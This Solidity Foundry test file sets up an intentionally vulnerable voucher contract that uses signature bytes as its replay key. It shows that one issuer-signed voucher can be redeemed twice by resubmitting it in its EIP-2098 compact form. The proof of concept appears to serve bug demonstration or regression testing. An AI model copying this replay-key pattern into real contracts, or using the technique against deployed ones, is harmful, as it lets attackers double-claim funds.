// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "../contracts/utils/cryptography/ECDSA.sol";

/// Voucher redeemer that, like many integrations, uses the signature bytes as the replay key.
contract VoucherVault {
    address public immutable issuer;
    mapping(bytes32 => bool) public usedSig;
    mapping(address => uint256) public credited;
    uint256 public totalPaid;

    constructor(address _issuer) {
        issuer = _issuer;
    }

    function redeem(address to, uint256 amount, bytes memory signature) external returns (bool) {
        bytes32 key = keccak256(signature);
        if (usedSig[key]) return false;
        bytes32 digest = ECDSA.toEthSignedMessageHash(keccak256(abi.encode(to, amount)));
        (address signer, ECDSA.RecoverError err) = ECDSA.tryRecover(digest, signature);
        if (err != ECDSA.RecoverError.NoError || signer != issuer) return false;
        usedSig[key] = true;
        credited[to] += amount;
        totalPaid += amount;
        return true;
    }
}

contract CompactMalleabilityTest is Test {
    uint256 internal issuerKey = 0xA11CE;
    address internal issuer;
    address internal attacker = address(0xBEEF);
    VoucherVault internal vault;

    function setUp() public {
        issuer = vm.addr(issuerKey);
        vault = new VoucherVault(issuer);
    }

    function _sign(address to, uint256 amount) internal returns (uint8 v, bytes32 r, bytes32 s) {
        bytes32 digest = ECDSA.toEthSignedMessageHash(keccak256(abi.encode(to, amount)));
        (v, r, s) = vm.sign(issuerKey, digest);
    }

    function _compact(uint8 v, bytes32 r, bytes32 s) internal pure returns (bytes memory) {
        bytes32 vs = bytes32((uint256(v - 27) << 255) | uint256(s));
        return abi.encodePacked(r, vs);
    }

    /// Proof: one 100-unit voucher is redeemed twice, once in 65-byte form and once in its
    /// 64-byte EIP-2098 form, because tryRecover(bytes32,bytes) accepts both encodings.
    function test_compactSignatureReplaysVoucher() public {
        (uint8 v, bytes32 r, bytes32 s) = _sign(attacker, 100);
        bytes memory full = abi.encodePacked(r, s, v);
        bytes memory compact = _compact(v, r, s);

        vault.redeem(attacker, 100, full);
        vault.redeem(attacker, 100, compact);

        assertEq(vault.credited(attacker), 200, "one 100-unit voucher should have been credited twice");
        assertEq(vault.totalPaid(), 200);

        // The library itself recovers the issuer from the compact twin of the same signature.
        bytes32 digest = ECDSA.toEthSignedMessageHash(keccak256(abi.encode(attacker, uint256(100))));
        (address fromCompact, ) = ECDSA.tryRecover(digest, compact);
        assertEq(fromCompact, issuer, "compact form recovers the issuer");
    }

    /// Control: the standard 65-byte signature is redeemed once and its exact replay is refused.
    function test_standardSignatureRedeemsOnce() public {
        (uint8 v, bytes32 r, bytes32 s) = _sign(attacker, 50);
        bytes memory full = abi.encodePacked(r, s, v);

        vault.redeem(attacker, 50, full);
        vault.redeem(attacker, 50, full);

        assertEq(vault.credited(attacker), 50);
        assertEq(vault.totalPaid(), 50);
    }
}
